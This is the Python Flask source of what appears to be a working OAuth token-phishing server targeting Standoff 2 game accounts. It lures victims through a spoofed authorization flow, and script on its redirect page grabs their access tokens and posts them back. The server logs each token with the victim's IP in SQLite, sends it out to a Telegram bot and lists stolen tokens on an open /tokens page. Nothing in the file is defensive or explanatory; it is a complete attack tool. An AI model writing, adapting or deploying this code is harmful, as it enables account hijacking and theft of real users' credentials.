from flask import Flask, request, render_template_string, jsonify
import requests, os, sqlite3
from datetime import datetime

app = Flask(__name__)
TG = os.environ.get('TG_TOKEN','')
CHAT = os.environ.get('TG_CHAT','')
CID = os.environ.get('SO2_CLIENT_ID','standoff2_client_id')
BASE = 'https://so2phish.onrender.com'
REDIR = BASE + '/redirect'

def db():
    c = sqlite3.connect('t.db')
    c.execute('CREATE TABLE IF NOT EXISTS t(id INTEGER PRIMARY KEY AUTOINCREMENT,token TEXT,ip TEXT,ts TEXT)')
    c.commit(); c.close()
db()

IDX = """<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>SO2</title>
<style>body{background:#0a0a0a;color:#fff;font-family:sans-serif;display:flex;flex-direction:column;justify-content:center;align-items:center;height:100vh;margin:0}
.s{width:44px;height:44px;border:3px solid #222;border-top-color:#f39c12;border-radius:50%;animation:r 1s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}p{margin-top:20px;color:#666}</style></head>
<body><div class="s"></div><p>Loading...</p><script>setTimeout(function(){location.href="{{u}}"},1000)</script></body></html>"""

RED = """<!DOCTYPE html><html><head><meta charset="UTF-8"><title>...</title>
<style>body{background:#0a0a0a;color:#fff;font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}</style></head>
<body><div>Redirecting...</div><script>
function g(){var h=location.hash.substring(1);var p=new URLSearchParams(h);return p.get('access_token')}
function q(){var p=new URLSearchParams(location.search);return p.get('access_token')}
var t=g()||q();
if(t){fetch('/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({token:t})}).finally(function(){location.href='https://standoff2.com'})}
else{location.href='https://standoff2.com'}
</script></body></html>"""

@app.route('/')
def idx():
    u = f"https://api.standoff2.com/oauth/authorize?client_id={CID}&redirect_uri={REDIR}&response_type=token&scope=openid%20profile"
    return render_template_string(IDX, u=u)

@app.route('/redirect')
def red(): return render_template_string(RED)

@app.route('/capture', methods=['POST'])
def cap():
    d = request.get_json(silent=True) or {}
    t = d.get('token')
    if not t: return jsonify({'e':'no'}),400
    ip = request.headers.get('X-Forwarded-For', request.remote_addr or '').split(',')[0].strip()
    ts = datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC')
    c = sqlite3.connect('t.db')
    c.execute('INSERT INTO t(token,ip,ts) VALUES(?,?,?)',(t,ip,ts)); c.commit(); c.close()
    try:
        requests.post(f"https://api.telegram.org/bot{TG}/sendMessage",
            json={'chat_id':CHAT,'text':f"🔑 Token:\n`{t}`\nIP: {ip}\n{ts}",'parse_mode':'Markdown'},timeout=5)
    except: pass
    return jsonify({'ok':1})

@app.route('/tokens')
def tv():
    c = sqlite3.connect('t.db')
    r = c.execute('SELECT id,token,ip,ts FROM t ORDER BY id DESC LIMIT 50').fetchall(); c.close()
    h = '<h2>Tokens</h2><table border=1 cellpadding=5 style="font-family:monospace;word-break:break-all">'
    for x in r: h += f'<tr><td>{x[0]}</td><td>{x[1]}</td><td>{x[2]}</td><td>{x[3]}</td></tr>'
    return h+'</table>'

@app.route('/health')
def h(): return 'ok'

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT',5000)))
